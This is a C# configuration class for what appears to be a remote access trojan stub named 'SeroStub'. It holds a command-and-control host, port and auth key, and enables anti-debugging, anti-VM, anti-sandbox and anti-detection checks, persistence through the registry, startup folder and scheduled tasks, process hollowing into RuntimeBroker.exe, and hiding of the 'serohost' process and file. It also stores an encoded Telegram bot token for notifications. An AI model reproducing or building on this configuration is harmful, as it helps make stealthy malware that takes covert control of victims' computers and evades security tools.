namespace SeroStub;

internal static class Config
{
    public static readonly string[] Hosts = new[] { "localhost" };
    public const int Port = 2727;
    public const bool UseMutex = true;
    public const string MutexName = "Global\\90cd646e20964067bc9d039cb8d01a90";

    public const bool AntiDebug = true;
    public const bool AntiVM = true;
    public const bool AntiDetect = true;
    public const bool AntiSandbox = true;
    public const bool BlockCis = false;

    public const bool PersistRegistry = true;
    public const bool PersistStartup = true;
    public const bool PersistTask = true;
    public const string PersistName = "serohost";

    public const bool AntiKill = false;
    public const bool EnableWatchdog = false;
    public const bool EnableHollowing = true;
    public const string HollowTarget = "RuntimeBroker.exe";

    public const string AuthKey = "XbrUQWE1lZfTR4+Ho8LI73lW/1gjQiEq";
    public const string CertHash = "700A8415A26C242E4A77FC13CE862990AD2E754A988DB535291B7CCD1ACBB14C";

    // Unique per build — changes the compiled binary hash even with identical settings
    public const string BuildId = "33e8e778e52c45a3b3f4108054012a31";

    public const int ReconnectDelayMs = 5000;
    public const int HeartbeatIntervalMs = 3000;

    public const string ClientIdPrefix = "";

    // HiddenProcessName = install filename without extension = DLL prefix
    // The hook DLL reads its own filename as the prefix and hides everything starting with it.
    public const string HiddenProcessName = "serohost";
    public const string HiddenFileName = "serohost.exe";

    public const bool EnableRootkit = false;
    public static readonly byte[] HookDllBytes   = Array.Empty<byte>();
    public static readonly byte[] HookDllBytes32 = Array.Empty<byte>();

    // Telegram notification (SFC64-encoded — never stored as plaintext in binary)
    public const bool TelegramEnabled = false;
    public static readonly byte[] TelegramTokenSfc   = new byte[] { 32, 183, 57, 175, 150, 209, 234, 114, 208, 122, 121, 120, 199, 50, 247, 111, 69, 253, 211, 148, 174, 153, 220, 74, 28, 85, 141, 194, 229, 229, 208, 56, 103, 254, 143, 111, 240, 239, 66, 192, 127, 140, 77, 250, 3, 194 };
    public static readonly byte[] TelegramChatId1Sfc = new byte[] { 41, 184, 57, 170, 148, 211, 226, 119, 211, 125 };
    public static readonly byte[] TelegramChatId2Sfc = new byte[] {  };
    public static readonly byte[] TelegramSfcSeed    = new byte[] { 167, 185, 6, 123, 44, 41, 240, 83, 130, 173, 104, 217, 55, 197, 248, 108, 200, 4, 110, 161, 87, 211, 51, 41, 239, 106, 74, 222, 161, 120, 221, 14 };
}
